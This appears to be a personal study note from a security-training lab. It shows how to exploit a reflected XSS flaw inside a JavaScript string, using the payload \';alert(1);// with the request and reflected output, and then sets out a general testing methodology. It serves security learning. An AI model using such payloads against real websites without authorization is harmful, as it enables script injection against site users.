## Lab Information

- **Category:** Cross-Site Scripting (XSS)
    
- **Type:** Reflected XSS
    
- **Context:** JavaScript String
    
- **Difficulty:** Apprentice
    

---

## Objective

Exploit a reflected XSS vulnerability in the search query tracking functionality by breaking out of a JavaScript string and executing the `alert()` function.

---

## Vulnerability

The `search` parameter is reflected inside a JavaScript string:

```javascript
var searchTerms = 'USER_INPUT';
```

The application applies different protections depending on the character:

|Character|Protection|
|---|---|
|`<`|HTML-encoded|
|`>`|HTML-encoded|
|`"`|HTML-encoded|
|`'`|JavaScript escaped|
|`\`|Important for JavaScript parsing|

Because `<` and `>` are encoded, HTML tag injection is not the appropriate approach.

The vulnerability can instead be exploited by understanding how the application escapes the single quote and how JavaScript interprets backslashes.

---

# Testing Process

## 1. Identify the Reflection

Start with a harmless value:

```text
aaaaa
```

The response contains:

```javascript
var searchTerms = 'aaaaa';
```

This confirms that the `search` parameter is reflected inside a JavaScript string.

---

## 2. Identify the Context

The important source code is:

```javascript
var searchTerms = 'USER_INPUT';
```

Therefore the context is:

```text
JavaScript
    ↓
Single-quoted string
```

---

## 3. Test a Backslash and Quote

Initial test:

```text
\'alert(1);//
```

The application reflects it as:

```javascript
var searchTerms = '\\'alert(1);//';
```

This is important because the application has transformed the input.

The original:

```text
\'
```

becomes effectively:

```text
\\'
```

The additional backslash changes how the JavaScript parser interprets the following quote.

---

# 4. Test HTML Injection

A `<script>` payload was also tested:

```html
\'<script>alert(1)</script>;//
```

The response contained:

```javascript
var searchTerms = '\\'&lt;script&gt;alert(1)&lt;/script&gt;;//';
```

This confirms that:

```text
<
>
```

are HTML-encoded.

Therefore:

```html
<script>alert(1)</script>
```

cannot be used directly.

---

# 5. Successful Payload

The successful payload was:

```text
\';alert(1);//
```

Request:

```http
GET /?search=\';alert(1);// HTTP/2
```

The application reflected it as:

```javascript
var searchTerms = '\\';alert(1);//';
```

Now the JavaScript parser interprets the injected code as separate JavaScript rather than part of the original string.

Conceptually:

```javascript
var searchTerms = '\\';
alert(1);
//';
```

The injected:

```javascript
alert(1)
```

is therefore executed.

---

# Payload Breakdown

```text
\
```

The backslash interacts with the application's escaping mechanism.

---

```text
'
```

Provides the quote needed to terminate the JavaScript string after the escaping transformation.

---

```text
;
```

Terminates the JavaScript statement.

---

```javascript
alert(1)
```

Executes JavaScript.

---

```text
;
```

Terminates the injected statement.

---

```text
//
```

Comments out the remaining characters on the JavaScript line.

---

# Why the Payload Works

The key is understanding the difference between:

### Application escaping

The application escapes the single quote.

### JavaScript parsing

The JavaScript parser then interprets the resulting backslash/quote sequence.

The payload uses the escaping behavior to produce JavaScript equivalent to:

```javascript
var searchTerms = '\\';
alert(1);
//';
```

Instead of:

```javascript
var searchTerms = 'PAYLOAD';
```

This allows the injected `alert(1)` to execute as JavaScript code.

---

# Why `<script>` Failed

The application HTML-encodes angle brackets:

```text
< → &lt;
> → &gt;
```

Therefore:

```html
<script>alert(1)</script>
```

becomes:

```html
&lt;script&gt;alert(1)&lt;/script&gt;
```

The browser treats this as text rather than an HTML script element.

So this is a **JavaScript-context XSS**, not an HTML-context XSS.

---

# Context Analysis

The important reasoning process was:

```text
Reflection
    ↓
JavaScript string
    ↓
Single-quoted
    ↓
' is escaped
    ↓
< > are HTML-encoded
    ↓
HTML payload ❌
    ↓
Analyze backslash behavior
    ↓
Manipulate JavaScript escaping
    ↓
Break out of string
    ↓
JavaScript execution
```

---

# Bug Bounty Methodology

When you discover a parameter reflected inside JavaScript:

## Step 1 — Confirm Reflection

```text
test123
```

---

## Step 2 — Identify the Context

Look for:

```javascript
var x = 'INPUT';
```

or:

```javascript
var x = "INPUT";
```

or:

```javascript
var x = `INPUT`;
```

---

## Step 3 — Identify Character Handling

Test:

```text
'
"
\
<
>
`
```

Determine which characters are:

- Encoded
    
- Escaped
    
- Removed
    
- Reflected unchanged
    

---

## Step 4 — Understand the Parser

Don't just look at your original payload.

Compare:

```text
Input
```

with:

```text
Reflected JavaScript
```

Then determine how the JavaScript engine will actually parse it.

---

## Step 5 — Verify Execution

A successful XSS requires actual JavaScript execution.

For lab testing:

```javascript
alert(1)
```

is sufficient to confirm execution.

---

# Key Takeaways

- Always identify the XSS context before choosing a payload.
    
- HTML encoding of `<` and `>` does not automatically prevent JavaScript-context XSS.
    
- A single quote may be escaped, but the interaction between `\` and `'` can still be important.
    
- Always compare the original input with the reflected JavaScript.
    
- Understanding JavaScript parsing is more valuable than memorizing payloads.
    
- `//` can be used to comment out the remaining characters after breaking out of a JavaScript string.
    
- A payload that works in an HTML context may fail completely in a JavaScript context.
    

---

# Testing Checklist

-  Identify reflected parameter
    
-  Confirm reflection
    
-  Identify JavaScript context
    
-  Identify string delimiter
    
-  Test single quote
    
-  Test backslash behavior
    
-  Test angle brackets
    
-  Observe HTML encoding
    
-  Analyze reflected JavaScript
    
-  Break out of the string
    
-  Inject JavaScript
    
-  Comment remaining code
    
-  Confirm `alert()` execution
    

---

# Related Notes

- [[03-Reflected-XSS]]
    
- [[06-XSS-Context-Analysis]]
    
- [[09-JavaScript-Context-XSS]]
    
- [[10-Template-Literal-XSS]]
    
- [[12-XSS-Filter-Bypass]]
    
- [[17-XSS-Payload-CheatSheet]]
    
- [[18-XSS-Bug-Bounty-Methodology]]